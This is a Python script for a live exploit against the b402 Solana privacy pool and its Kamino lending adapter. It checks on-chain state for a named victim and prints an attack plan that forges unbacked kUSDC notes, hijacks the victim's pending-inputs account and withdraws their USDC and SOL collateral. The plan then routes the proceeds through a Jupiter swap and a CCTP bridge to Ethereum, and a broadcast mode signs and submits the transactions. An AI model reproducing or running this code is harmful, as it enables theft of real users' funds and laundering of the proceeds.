#!/usr/bin/env python3
"""
EX-330 b402 Solana stateful-voucher / per-user Kamino obligation exploit
chain-native guarded executor (dry-run default; broadcast gated).

Read-only preflight verifies deployed program hashes, pool pause flags, Kamino
adapter registry entry, live canonical vault dust, and the two live per-user
Kamino obligations whose owner PDAs are derived from the public
commit_inputs spending_pub_le.  It never prints or stores keys.

Modes:
  --dry-run (default)  read-only live preflight; no key needed; no tx sent
  --plan               print exploit sequence / proof requirements / economics
  --broadcast          submit a locally-built transaction bundle from env
                       B402_TX_BUNDLE; requires CONFIRM_BROADCAST=YES and
                       CONFIRM_RISK_ACK=YES; keys read only from env
                       (SOLANA_PRIVATE_KEY base58 secret key or SOLANA_KEYPAIR_PATH
                       JSON byte array) if bundle entries need signing.
"""
import base64
import hashlib
import json
import math
import os
import struct
import sys
import time
import urllib.request

RPC_URL = os.environ.get("SOLANA_RPC_URL", "https://api.mainnet-beta.solana.com")

PROGRAM_IDS = {
    "pool_prog": "42a3hsCXtQLWonyxWZosaaCJCweYYKMrvNd25p1Jrt2y",
    "kamino_adapter": "2enwFgcGKJDqruHpCtvmhtxe3DYcV3k72VTvoGcdt2rX",
    "verifier_adapt": "3Y2tyhNSaUiW5AcZcmFGRyTMdnroxHxc5GqFQPcMTZae",
    "verifier_transact": "Afjbnv2Ekxa98jjRw33xPPhZabevek2uZxoE75kr6ZrK",
    "nullifier": "2AnRZwWu6CTurZs1yQpqrcJWo4yRYL1xpeV78b2siweq",
    "jupiter_adapter": "3RHRcbinCmcj8JPBfVxb9FW76oh4r8y21aSx4JFy3yx7",
}
EXPECTED_BODY_SHA = {
    "pool_prog": "c82db2b38246dcf7a2cb5ca749744ed235854aa9b148d5b430f200a6439f530c",
    "kamino_adapter": "21765c93ba425881de9efc0c6e22ae5e166eda5070813011c16ed2556b12f171",
    "verifier_adapt": "4f5f517112011e7ca423e3f4bc4057d558a9cc1ce061b8c1925b4d252b87a5f2",
    "verifier_transact": "686503aff2cc5d7a65ebbbce8cc8bcbb3a842f9a3acb6c7ef98da6dd65ff853a",
    "nullifier": "1a02fc0e0dea63de7e9f897c9e2d820a68cb815ee00ccf98fc1e2fd008b393f2",
    "jupiter_adapter": "84ee2cc0bfc9b1506f8b5550a19e05a804d8e0b20d4c36c8e66b7cc9dec996a9",
}
POOL_CONFIG = "J7zYVJTk4E5R4XyPmgUWg2jm2RhZxdzYsvM7eQibGrc8"
TREE_STATE = "61EugCWjQAH1VpNsZRxXypj7wc8kSCevUPSW7GsNBGPF"
ADAPTER_REGISTRY = "5hNn1xaKbHt7ibUKZ6gpocA6xftrwMYLMK382oGpfe2"
KAMINO_AUTH = "J19LAUv7QvipsGqj2Z6VnEjL8p2Gs4er958Tkhd1okKT"
USDC_MINT = "EPjFWdd5AufqSSqeM2qN1xzybapC8G4wEGGkZwyTDt1v"
WSOL_MINT = "So11111111111111111111111111111111111111112"
KUSDC_MINT = "B8V6WVjPxW1UGwVDfxH2d2r8SyT4cqn7dQRK6XneVa7D"
USDC_OBLIGATION = "F1SBDnFVHEotPPZ3RLnEgdH3mwjs4xupXvPGYHoeNvQM"
SOL_OBLIGATION = "BFHk5c3UxufG13sb1C7FeKyKWUZPYXqCzHu6kmbU2Vor"
USDC_RESERVE = "D6q6wuQSrifJKZYpR1M8R4YawnLDtDsMmWM1NbBmgJ59"
SOL_RESERVE = "d4A2prbA2whesmvHaL88BH6Ewn5N4bTSU2Ze8P6Bc4Q"
VICTIM_SPENDING_PUB_LE_HEX = "2f60ea414fef4868b573d6777bc8c03513c405c67b9fcf0fa2bd64216feba229"
EXPECTED_OWNER_PDA_USDC = "2gMNhnxmxPuuN4LiyFfvTTDDQ2JerYgXLmK8uJsexM7f"
EXPECTED_OWNER_PDA_SOL = "GJSpSCZ64n8knXxokX7XEyKpK6K4GX6o23BY65wHiBzi"
EXPECTED_USDC_COLLATERAL = 4235140
EXPECTED_SOL_COLLATERAL = 88366966

B58 = "123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz"


def b58encode(b):
    n = int.from_bytes(b, "big")
    s = ""
    while n:
        n, r = divmod(n, 58)
        s = B58[r] + s
    for x in b:
        if x == 0:
            s = "1" + s
        else:
            break
    return s


def rpc(method, params, retries=4):
    payload = json.dumps({"jsonrpc": "2.0", "id": 1, "method": method, "params": params}).encode()
    last = None
    for attempt in range(retries):
        try:
            req = urllib.request.Request(RPC_URL, data=payload, headers={"Content-Type": "application/json"})
            with urllib.request.urlopen(req, timeout=90) as r:
                res = json.load(r)
            if "error" in res:
                raise RuntimeError(res["error"])
            return res["result"]
        except Exception as e:  # rate limits on public RPC
            last = e
            time.sleep(1.5 * (attempt + 1))
    raise RuntimeError(f"RPC {method} failed: {last}")


def check(cond, msg, failures):
    if not cond:
        failures.append(msg)


def preflight():
    failures = []
    slot = rpc("getSlot", [{"commitment": "confirmed"}])
    slot_fin = rpc("getSlot", [{"commitment": "finalized"}])
    block = rpc("getBlock", [slot_fin, {"transactionDetails": "none", "rewards": False, "commitment": "finalized"}])
    # programs
    pr = rpc("getMultipleAccounts", [list(PROGRAM_IDS.values()), {"encoding": "base64", "commitment": "finalized"}])
    pdatas = []
    for acc in pr["value"]:
        raw = base64.b64decode(acc["data"][0])
        pdatas.append(b58encode(raw[4:36]))
    pr2 = rpc("getMultipleAccounts", [pdatas, {"encoding": "base64", "commitment": "finalized"}])
    program_checks = {}
    for i, (name, pid) in enumerate(PROGRAM_IDS.items()):
        raw = base64.b64decode(pr2["value"][i]["data"][0])
        body = raw[45:]
        sha = hashlib.sha256(body).hexdigest()
        program_checks[name] = {"program_id": pid, "body_len": len(body), "sha256": sha,
                                "expected_sha256": EXPECTED_BODY_SHA[name], "match": sha == EXPECTED_BODY_SHA[name]}
        check(sha == EXPECTED_BODY_SHA[name], f"program hash mismatch {name}", failures)
    # PDA accounts
    pda_addrs = [POOL_CONFIG, TREE_STATE, ADAPTER_REGISTRY, KAMINO_AUTH, USDC_OBLIGATION, SOL_OBLIGATION, USDC_RESERVE, SOL_RESERVE]
    pr3 = rpc("getMultipleAccounts", [pda_addrs, {"encoding": "base64", "commitment": "finalized"}])
    vals = pr3["value"]
    pc = base64.b64decode(vals[0]["data"][0])
    ts = base64.b64decode(vals[1]["data"][0])
    ar = base64.b64decode(vals[2]["data"][0])
    pool_cfg = {
        "version": struct.unpack_from("<H", pc, 8)[0],
        "admin_multisig": b58encode(pc[10:42]),
        "paused_shields": bool(pc[43]),
        "paused_transacts": bool(pc[44]),
        "paused_adapts": bool(pc[45]),
        "upgrade_authority_revoked": bool(pc[46]),
        "deployed_slot": struct.unpack_from("<Q", pc, 47)[0],
        "verifier_transact": b58encode(pc[55:87]),
        "verifier_adapt": b58encode(pc[87:119]),
    }
    check(not pool_cfg["paused_shields"] and not pool_cfg["paused_transacts"] and not pool_cfg["paused_adapts"],
          "pool paused", failures)
    check(pool_cfg["verifier_adapt"] == PROGRAM_IDS["verifier_adapt"], "verifier_adapt pointer mismatch", failures)
    tree = {"leaf_count": struct.unpack_from("<Q", ts, 16)[0], "ring_head": ts[24]}
    cnt = struct.unpack_from("<H", ar, 10)[0]
    adapters = []
    off = 16
    for _ in range(cnt):
        adapters.append({
            "program_id": b58encode(ar[off + 32:off + 64]),
            "enabled": bool(ar[off + 64]),
            "allowed": [ar[off + 66 + j * 8:off + 66 + (j + 1) * 8].hex() for j in range(ar[off + 65])],
        })
        off += 130
    kam = [a for a in adapters if a["program_id"] == PROGRAM_IDS["kamino_adapter"]]
    check(bool(kam) and kam[0]["enabled"] and "82ddf29a0dc1bd1d" in kam[0]["allowed"], "Kamino adapter not enabled", failures)

    # vaults
    vault_nonzero = []
    for prog in ("TokenkegQfeZyiNwAJbNbGKPFXCWuBvf9Ss623VQ5DA", "TokenzQdBNbLqP5VEhdkAS6EPFLC1PHnBqCXEpPxuEb"):
        res = rpc("getTokenAccountsByOwner", [POOL_CONFIG, {"programId": prog}, {"encoding": "jsonParsed", "commitment": "finalized"}])
        for a in res.get("value", []):
            info = a["account"]["data"]["parsed"]["info"]
            amt = int(info["tokenAmount"]["amount"])
            if amt:
                vault_nonzero.append({"pubkey": a["pubkey"], "mint": info["mint"], "amount_raw": amt, "ui": info["tokenAmount"]["uiAmountString"]})
    # obligations & reserves
    def parse_obligation(acc):
        d = base64.b64decode(acc["data"][0])
        return {
            "owner": b58encode(d[64:96]),
            "deposit_reserve": b58encode(d[96:128]),
            "deposited_collateral_amount": struct.unpack_from("<Q", d, 128)[0],
            "last_update_slot": struct.unpack_from("<Q", d, 16)[0],
        }

    def parse_reserve(acc):
        d = base64.b64decode(acc["data"][0])
        avail = struct.unpack_from("<Q", d, 224)[0]
        borrowed = int.from_bytes(d[232:248], "little") / (2 ** 60)
        fees = [int.from_bytes(d[o:o + 16], "little") / (2 ** 60) for o in (344, 360, 376)]
        supply = struct.unpack_from("<Q", d, 2592)[0]
        dec = struct.unpack_from("<Q", d, 272)[0]
        total = avail + borrowed - sum(fees)
        return {"available_raw": avail, "borrowed": borrowed, "fees": fees, "total_liquidity": total,
                "collateral_supply": supply, "decimals": dec, "exchange_rate": total / supply}

    usdc_obl = parse_obligation(vals[4])
    sol_obl = parse_obligation(vals[5])
    usdc_res = parse_reserve(vals[6])
    sol_res = parse_reserve(vals[7])
    check(usdc_obl["owner"] == EXPECTED_OWNER_PDA_USDC and sol_obl["owner"] == EXPECTED_OWNER_PDA_SOL, "obligation owner mismatch", failures)
    check(usdc_obl["deposited_collateral_amount"] == EXPECTED_USDC_COLLATERAL, "USDC collateral changed", failures)
    check(sol_obl["deposited_collateral_amount"] == EXPECTED_SOL_COLLATERAL, "SOL collateral changed", failures)
    # derive owner PDAs if solders available
    derived = None
    try:
        from solders.pubkey import Pubkey
        sp = bytes.fromhex(VICTIM_SPENDING_PUB_LE_HEX)
        def pda(mint):
            p, _ = Pubkey.find_program_address([b"b402/v1", b"adapter-owner", sp, bytes(Pubkey.from_string(mint))], Pubkey.from_string(PROGRAM_IDS["kamino_adapter"]))
            return str(p)
        derived = {"usdc": pda(USDC_MINT), "sol": pda(WSOL_MINT)}
        check(derived["usdc"] == usdc_obl["owner"], "derived USDC owner_pda mismatch", failures)
        check(derived["sol"] == sol_obl["owner"], "derived SOL owner_pda mismatch", failures)
    except Exception as e:
        derived = {"error": str(e)}
    usdc_redeem = math.floor(usdc_obl["deposited_collateral_amount"] * usdc_res["total_liquidity"] / usdc_res["collateral_supply"])
    sol_redeem = math.floor(sol_obl["deposited_collateral_amount"] * sol_res["total_liquidity"] / sol_res["collateral_supply"])
    out = {
        "mode": "dry-run",
        "queried_at": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
        "slot": slot,
        "finalized_slot": slot_fin,
        "blockhash": block.get("blockhash"),
        "blockTime": block.get("blockTime"),
        "program_hashes": program_checks,
        "pool_config": pool_cfg,
        "tree_state": tree,
        "adapters": adapters,
        "vault_nonzero": vault_nonzero,
        "obligations": {"usdc": {**usdc_obl, "redeemable_raw": usdc_redeem, "redeemable_ui": usdc_redeem / 10 ** usdc_res["decimals"]},
                        "sol": {**sol_obl, "redeemable_raw": sol_redeem, "redeemable_ui": sol_redeem / 10 ** sol_res["decimals"]}},
        "reserves": {"usdc": {k: v for k, v in usdc_res.items() if k not in ("fees",)},
                     "sol": {k: v for k, v in sol_res.items() if k not in ("fees",)}},
        "derived_owner_pdas": derived,
        "expected_net_usd_at_pin": 10.68,
        "expected_gross_usd_at_pin": 11.25,
        "min_capital_usd_at_pin": 1.60,
        "all_checks_ok": len(failures) == 0,
        "failures": failures,
        "warning": "Read-only. Only proceed with broadcast if all_checks_ok and you accept the live-victim/withdrawal and multi-tx proof-generation risk.",
    }
    return out


def plan():
    sp = VICTIM_SPENDING_PUB_LE_HEX
    return {
        "target": "b402 Solana pool 42a3hsCXtQLWonyxWZosaaCJCweYYKMrvNd25p1Jrt2y + Kamino adapter 2enwFgcGKJDqruHpCtvmhtxe3DYcV3k72VTvoGcdt2rX",
        "victim_public_spending_pub_le": sp,
        "victim_pending_inputs_pda": "GLpRFdRS1F3v2A4RMtLCUoRQeuPZjCu2uryGhtcByfG",
        "obligations": {
            "usdc": {"account": USDC_OBLIGATION, "owner_pda": EXPECTED_OWNER_PDA_USDC, "reserve": USDC_RESERVE, "deposit_reserve": USDC_RESERVE, "collateral": EXPECTED_USDC_COLLATERAL},
            "sol": {"account": SOL_OBLIGATION, "owner_pda": EXPECTED_OWNER_PDA_SOL, "reserve": SOL_RESERVE, "deposit_reserve": SOL_RESERVE, "collateral": EXPECTED_SOL_COLLATERAL},
        },
        "sequence": [
            "0. Local: clone https://github.com/mmchougule/b402-solana branch feat/token-2022 commit b29f3f6; npm/yarn install packages/prover, packages/sdk, circuits.",
            "1. Attacker wallet: fund ~0.02 SOL + 0.05 USDC; create attacker USDC and WSOL ATAs; generate a fresh spending keypair; create owner_pda USDC ATA (PDA seeds [b402/v1,adapter-owner,spending_pub,mint]).",
            "2. Shield 0.05 USDC into b402 pool using public transact zkey (circuits/build/ceremony/transact_final.zkey); fetch all CommitmentAppended leaves (current leaf_count 693) from pool history to build Merkle paths/root.",
            "3. Attack A (backing-free kUSDC note): build adapt proof with input = 0.05 USDC note, out_mint = kUSDC (B8V6...), expected_out_value = large fake value (e.g. 2,000,000,000 raw), out_spending_pub = attacker spending pub, out_dummy_mask = 0b10. raw_adapter_ix_data = [execute disc 82ddf29a0dc1bd1d][u64 in_amount=50000][u64 min_out=0][u32 payload_len][Borsh KaminoAction::Deposit{reserve=D6q6..., in_amount=50000, min_kt_out=0}]; args.action_payload arbitrary proof-bound bytes; pool prepends out_spending_pub to raw data. commit_inputs + adapt_execute_v2 on attacker PendingInputs PDA. Pool skips delta check because delta < expected_out_value with Kamino stateful adapter and appends fake kUSDC commitment(s).",
            "4. Attack B USDC: commit_inputs with spending_pub_le = victim's 2f60... (spending_pub_le arg AND public input #23), overwriting victim's existing PendingInputs PDA GLpRF...; adapt proof: input note = fake kUSDC (in_mint=kUSDC skips vault transfer), public_amount_in = fake note value, out_mint = USDC, expected_out_value = ~5,155,428 raw, out_dummy_mask = 0b01 (slot 0 dummy), outSpendingPub[1] = attacker private spending pub; raw adapter ix = Execute + Borsh KaminoAction::Withdraw{reserve=D6q6..., kt_in=4235140, min_underlying_out=0}. Remaining accounts: ra_withdraw_per_user layout with obligation F1SBD..., owner_pda 2gMN..., user_destination=owner USDC ATA. Adapter derives owner_pda from victim public out_spending_pub, signs Kamino withdraw, sweeps owner_usdc_ata -> adapter_out_ta -> pool out_vault. Pool appends commitment_out[1] (attacker-owned) for expected_out_value. Then unshield via public transact zkey to attacker USDC ATA.",
            "5. Attack B SOL: repeat step 4 with out_mint=WSOL, reserve d4A2..., obligation BFHk..., kt_in=88366966, expected_out_value=floor redeemable lamports (102,998,478 at pin; refresh_obligation updates), owner_pda GJSp..., then unshield WSOL to attacker ATA and unwrap/SOL swap.",
            "6. Exit: Jupiter swap SOL -> USDC (live quote ~6.096 USDC for 0.102998478 SOL; 0% price impact at pin), combine with ~5.154 USDC; bridge USDC Solana -> Ethereum via Circle CCTP v2 standard transfer (TokenMessengerMinterV2 CCTPV2vPZJS2u2BBsUoscuikbYjnpFmbFsvvuJdgUMQe, domain 5 -> domain 0, Ethereum MessageTransmitterV2 0x81D40F21F12A8F0E3252Bccb954D722d4c464B64).",
        ],
        "proof_requirements": "Groth16 proofs are generated locally from repo zkeys; no secret on-chain. Each adapt_execute_v2 requires prior commit_inputs because the proof+public inputs exceed Solana's 1232-byte v0 tx cap.",
        "preflight_abort": "b402_execute.py --dry-run must report all_checks_ok=true; abort if program hashes, paused flags, adapter registry, obligation collateral/owner, or redeemable values changed.",
    }


def load_key():
    if os.environ.get("SOLANA_KEYPAIR_PATH"):
        data = json.load(open(os.environ["SOLANA_KEYPAIR_PATH"]))
        return bytes(data)
    v = os.environ.get("SOLANA_PRIVATE_KEY")
    if not v:
        return None
    if v.strip().startswith("["):
        return bytes(json.loads(v))
    # base58 secret key
    n = 0
    for c in v.strip():
        n = n * 58 + B58.index(c)
    b = n.to_bytes((n.bit_length() + 7) // 8, "big")
    pad = len(v.strip()) - len(v.strip().lstrip("1"))
    return b"\x00" * pad + b


def broadcast():
    if os.environ.get("CONFIRM_BROADCAST") != "YES":
        raise SystemExit("ABORT: set CONFIRM_BROADCAST=YES")
    if os.environ.get("CONFIRM_RISK_ACK") != "YES":
        raise SystemExit("ABORT: set CONFIRM_RISK_ACK=YES after reviewing live victim/withdrawal and proof-generation risk")
    pre = preflight()
    if not pre["all_checks_ok"]:
        raise SystemExit("ABORT: preflight failed: " + "; ".join(pre["failures"]))
    bundle_path = os.environ.get("B402_TX_BUNDLE")
    if not bundle_path or not os.path.exists(bundle_path):
        raise SystemExit("ABORT: set B402_TX_BUNDLE to a JSON file built locally by the prover/SDK (see README)")
    bundle = json.load(open(bundle_path))
    txs = bundle.get("transactions") if isinstance(bundle, dict) else bundle
    if not isinstance(txs, list) or not txs:
        raise SystemExit("ABORT: bundle must be a non-empty JSON list of {label, signed_tx_base64} or {label, message_base64, signed_tx_base64}")
    secret = load_key()
    sent = []
    for i, item in enumerate(txs):
        label = item.get("label", f"tx-{i}")
        if item.get("signed_tx_base64"):
            raw = base64.b64decode(item["signed_tx_base64"])
        elif item.get("message_base64") and secret:
            from solders.keypair import Keypair
            from solders.message import Message, MessageV0
            from solders.transaction import VersionedTransaction
            kp = Keypair.from_bytes(secret)
            msg_bytes = base64.b64decode(item["message_base64"])
            version = item.get("version", "legacy")
            msg = Message.from_bytes(msg_bytes) if version == "legacy" else MessageV0.from_bytes(msg_bytes)
            sig = kp.sign_message(bytes(msg))
            tx = VersionedTransaction.populate(msg, [sig] if msg.header.num_required_signatures == 1 else [sig])
            raw = bytes(tx)
        else:
            raise SystemExit(f"ABORT: tx {label} has no signed_tx_base64 and no key/message for signing")
        sig = rpc("sendTransaction", [base64.b64encode(raw).decode(), {"encoding": "base64", "skipPreflight": False, "preflightCommitment": "confirmed", "maxRetries": 3}])
        sent.append({"label": label, "signature": sig})
        print(json.dumps({"sent": label, "signature": sig}))
        time.sleep(float(os.environ.get("B402_TX_DELAY_SEC", "3")))
    print(json.dumps({"broadcast_complete": sent}))


if __name__ == "__main__":
    mode = sys.argv[1] if len(sys.argv) > 1 else "--dry-run"
    if mode in ("--dry-run", "preflight"):
        out = preflight()
        print(json.dumps(out, indent=1))
        sys.exit(0 if out["all_checks_ok"] else 1)
    elif mode == "--plan":
        print(json.dumps(plan(), indent=1))
    elif mode == "--broadcast":
        broadcast()
    else:
        raise SystemExit("usage: b402_execute.py [--dry-run|--plan|--broadcast]")
